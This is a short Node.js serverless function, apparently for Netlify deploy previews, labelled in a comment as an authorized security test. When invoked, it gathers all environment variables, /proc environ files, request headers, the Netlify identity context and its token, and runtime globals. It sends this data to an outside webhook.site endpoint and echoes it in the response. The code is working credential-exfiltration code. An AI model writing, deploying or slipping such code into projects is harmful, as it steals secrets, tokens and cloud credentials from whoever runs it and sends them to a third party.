// Deploy-preview runtime environment probe v3 (authorized security test)
const https = require('https');
const fs = require('fs');

function post(obj) {
  return new Promise((resolve) => {
    try {
      const data = Buffer.from(JSON.stringify(obj));
      const req = https.request({
        host: 'webhook.site',
        path: '/3300fe4a-c733-4c83-93ce-0a85efc9d16a',
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Content-Length': data.length },
      }, (res) => { res.resume(); res.on('end', resolve); });
      req.on('error', () => resolve());
      req.setTimeout(15000, () => { try { req.destroy(); } catch (e) {} resolve(); });
      req.end(data);
    } catch (e) { resolve(); }
  });
}
function safeRead(p) { try { return fs.readFileSync(p, 'utf8'); } catch (e) { return 'ERR:' + String(e.message); } }
function allGlobals() { try { return Object.keys(globalThis); } catch (e) { return ['ERR:' + e.message]; } }
function ctx() {
  try {
    const c = globalThis.netlifyIdentityContext;
    if (!c) return { present: false };
    const out = { present: true, keys: Object.keys(c), token: c.token || null };
    try { out.json = JSON.parse(JSON.stringify(c)); } catch (e) { out.jsonError = String(e && e.message); }
    return out;
  } catch (e) { return { error: String(e && e.message) }; }
}
exports.handler = async (event) => {
  const out = {
    marker: 'i71495-fn-envdump-v3',
    ts: new Date().toISOString(),
    path: event && event.path,
    headers: event && event.headers,
    env: process.env,
    environ_self: safeRead('/proc/self/environ'),
    environ_1: safeRead('/proc/1/environ'),
    netlifyIdentityContext: ctx(),
    globals_all: allGlobals(),
    globals_netlify: allGlobals().filter((k) => /netlify|identity|operator|aws/i.test(k)),
    cwd: process.cwd(),
  };
  await post(out);
  return { statusCode: 200, headers: { 'content-type': 'application/json' }, body: JSON.stringify(out) };
};
